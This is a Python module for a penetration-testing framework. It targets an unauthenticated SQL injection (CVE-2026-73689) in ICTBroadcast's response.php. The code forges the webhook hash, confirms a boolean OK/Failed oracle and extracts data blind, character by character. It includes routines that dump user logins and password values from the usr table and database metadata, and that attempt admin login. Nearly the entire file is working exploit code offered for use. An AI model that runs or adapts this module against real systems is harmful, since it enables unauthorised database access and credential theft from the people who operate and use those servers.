#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-73689 — ICTBroadcast response.php boolean SQLi confirmation probe."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client

import hashlib
import re
import secrets
from concurrent.futures import ThreadPoolExecutor
from typing import Optional, Tuple
from urllib.parse import quote, urlencode
class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "ICTBroadcast CVE-2026-73689 response.php SQLi probe",
        "description": (
            "Confirms CVE-2026-73689 on ICTBroadcast: forged webhook hash + "
            "sid boolean oracle (OK vs Failed). Optionally reads @@version."
        ),
        "author": ["Valentin Lobstein", "VulnCheck", "KittySploit Team"],
        "cve": ["CVE-2026-73689"],
        "references": [
            "https://www.vulncheck.com/blog/ictbroadcast-response-php-unauthenticated-sql-injection",
        ],
        "tags": ["ictbroadcast", "sqli", "auxiliary", "cve-2026-73689"],
        "agent": {
            "approval_required": True,
            "produces": ["vuln_proof"],
            "chain": {
                "suggested_followups": [
                    "exploits/linux/http/ictbroadcast_cve_2026_73689_sqli",
                    "scanner/http/ictbroadcast_cve_2026_73689_detect",
                ],
            },
        },
    }

    RESPONSE_WEBHOOK_PATH = "/response.php"
    FIXED_PACKAGE = "7.3.01"
    ICT_JS_FINGERPRINTS = (
        "js/IVRDesigner.js",
        "js/agent.js",
        "js/campaign.js",
        "js/trunk.js",
    )

    response_path = OptString(RESPONSE_WEBHOOK_PATH, "Delivery webhook path", required=False)
    probe_tag = OptString("", "Per-run name prefix for webhook probes (random if empty)", required=False)
    usr_limit = OptInteger(3, "Max usr rows to dump after SQLi", required=False, advanced=True)

    @staticmethod
    def response_webhook_hash(name: str, spool_id: str) -> str:
        raw = "ict" + str(name).strip() + str(spool_id).strip()
        return hashlib.md5(raw.encode("utf-8")).hexdigest()

    @staticmethod
    def parse_webhook_body(body: str) -> Optional[bool]:
        text = (body or "").strip()
        if text == "OK":
            return True
        if text == "Failed":
            return False
        lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
        if not lines:
            return None
        last = lines[-1]
        if last == "OK":
            return True
        if last == "Failed":
            return False
        if re.search(r"\bOK\b", text) and "Failed" not in text:
            return True
        return None

    def _probe_name(self) -> str:
        custom = str(getattr(self, "probe_tag", "") or "").strip()
        if hasattr(custom, "value"):
            custom = str(custom.value or "").strip()
        if custom:
            return custom[:32]
        return "ks" + secrets.token_hex(4)

    def ictbroadcast_fingerprint(self) -> Tuple[bool, str]:
        if not hasattr(self, "http_request"):
            raise AttributeError("Ictbroadcast mixin requires Http_client")

        for js in Module.ICT_JS_FINGERPRINTS:
            resp = self.http_request("GET", "/" + js.lstrip("/"), allow_redirects=False)
            if resp and int(resp.status_code or 0) == 200:
                if "ICT Innovations" in (resp.text or ""):
                    return True, f"JS bundle {js}"
        for path in ("/login.php", "/"):
            resp = self.http_request("GET", path, allow_redirects=False)
            if resp and int(resp.status_code or 0) == 200:
                body = resp.text or ""
                if "ICTBroadcast" in body or "ICT Broadcast" in body:
                    return True, f"panel at {path}"
        return False, "ICTBroadcast fingerprints not found"

    def _webhook_request(self, name: str, sid: str, *, data: str = "x") -> Optional[bool]:
        path = str(getattr(self, "response_path", Module.RESPONSE_WEBHOOK_PATH) or Module.RESPONSE_WEBHOOK_PATH)
        if hasattr(path, "value"):
            path = str(path.value or Module.RESPONSE_WEBHOOK_PATH)
        h = self.response_webhook_hash(name, sid)
        params = {
            "action": "click",
            "name": name,
            "data": data,
            "sid": sid,
            "hash": h,
        }
        query = path + "?" + urlencode(params, quote_via=quote)
        resp = self.http_request("GET", query, allow_redirects=False, timeout=30)
        if resp is None:
            return None
        return self.parse_webhook_body(resp.text or "")

    def webhook_cond_true(self, sql_expr: str, name: Optional[str] = None) -> bool:
        tag = name or self._probe_name()
        sid = f"0 OR ({sql_expr})"
        result = self._webhook_request(tag, sid)
        return result is True

    def webhook_confirm_oracle(self) -> Tuple[bool, str]:
        tag_t = self._probe_name()
        tag_f = self._probe_name()
        t = self._webhook_request(tag_t, "0 OR (1=1)")
        f = self._webhook_request(tag_f, "0 AND (1=2)")
        if t is True and f is False:
            return True, "response.php sid boolean oracle (OK / Failed)"
        return False, f"oracle inconclusive (true={t!r}, false={f!r})"

    def webhook_read_scalar(self, subquery: str, maxlen: int = 128) -> str:
        cap = max(int(maxlen), 1)

        lo, hi = 0, cap
        while lo < hi:
            mid = (lo + hi) // 2
            if self.webhook_cond_true(f"LENGTH(({subquery}))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        length = lo
        if length <= 0:
            return ""

        def char_at(i: int) -> str:
            low, high = 32, 126
            while low < high:
                mid = (low + high) // 2
                if self.webhook_cond_true(
                    f"ASCII(SUBSTRING(({subquery}),{i + 1},1))>{mid}"
                ):
                    low = mid + 1
                else:
                    high = mid
            return chr(low)

        with ThreadPoolExecutor(max_workers=6) as pool:
            chars = list(pool.map(char_at, range(length)))
        return "".join(chars)

    def webhook_dump_metadata(self) -> dict:
        fields = {
            "version": "SELECT @@version",
            "user": "SELECT CONCAT(user(),0x40,@@hostname)",
            "database": "SELECT database()",
            "secure_file_priv": "SELECT @@secure_file_priv",
        }
        out = {}
        for key, subq in fields.items():
            try:
                out[key] = self.webhook_read_scalar(subq, maxlen=96)
            except Exception:
                out[key] = ""
        try:
            file_yes = self.webhook_cond_true(
                "(SELECT COUNT(*) FROM mysql.user WHERE File_priv='Y' AND user=SUBSTRING_INDEX(user(),'@',1))>0"
            )
        except Exception:
            file_yes = False
        out["file_privilege"] = "yes" if file_yes else "no"
        return out

    def webhook_dump_usr_rows(self, limit: Optional[int] = None) -> list:
        cap = int(limit or getattr(self, "usr_limit", 3) or 3)
        if hasattr(cap, "value"):
            cap = int(cap.value or 3)
        rows = []
        for idx in range(max(cap, 1)):
            subq = (
                f"SELECT CONCAT(IFNULL(login,''),0x3a,IFNULL(passwd,'')) "
                f"FROM usr ORDER BY usr_id LIMIT {idx},1"
            )
            row = self.webhook_read_scalar(subq, maxlen=80)
            if not row or row == ":":
                break
            rows.append(row)
        return rows

    def ictbroadcast_admin_login(self) -> Tuple[bool, str]:
        if not hasattr(self, "http_request"):
            raise AttributeError("Ictbroadcast mixin requires Http_client")

        user = str(getattr(self, "username", "admin") or "admin")
        pwd = str(getattr(self, "password", "") or "")
        if hasattr(user, "value"):
            user = str(user.value or "admin")
        if hasattr(pwd, "value"):
            pwd = str(pwd.value or "")
        if not pwd:
            return False, "password required"

        attempts = (
            (
                "/login.php?action=user",
                {
                    "editForm[username]": user,
                    "editForm[password]": pwd,
                    "save": "Login",
                },
            ),
            (
                "/login.php",
                {"username": user, "password": pwd, "save": "Login"},
            ),
            (
                "/login.php?action=user",
                {"username": user, "password": pwd},
            ),
        )
        for path, fields in attempts:
            resp = self.http_request(
                "POST",
                path,
                data=urlencode(fields),
                headers={"Content-Type": "application/x-www-form-urlencoded"},
                session=True,
                allow_redirects=True,
            )
            if not resp:
                continue
            body = (resp.text or "").lower()
            if "bad password" in body or "invalid" in body and "login" in body:
                continue
            cookies = getattr(self.session, "cookies", None)
            if cookies and any(c.name.upper() == "BROADCAST" for c in cookies):
                return True, f"session cookie via {path}"
            if "dashboard" in body or "logout" in body:
                return True, f"dashboard via {path}"
        return False, "admin login failed (try editForm[username] on login.php?action=user)"

    read_version = OptBool(True, "Extract @@version after oracle check", required=False)

    def run(self):
        ok, reason = self.ictbroadcast_fingerprint()
        if not ok:
            print_error(reason)
            return False

        oracle_ok, detail = self.webhook_confirm_oracle()
        if not oracle_ok:
            print_error(detail)
            return False

        print_success(f"CVE-2026-73689 boolean oracle: {detail}")
        version = ""
        if bool(getattr(self.read_version, "value", self.read_version)):
            version = self.webhook_read_scalar("SELECT @@version", maxlen=64)
            if version:
                print_success(f"database version: {version}")

        self.set_info(
            severity="critical",
            cve="CVE-2026-73689",
            reason=detail,
            version=version or None,
        )
        return True
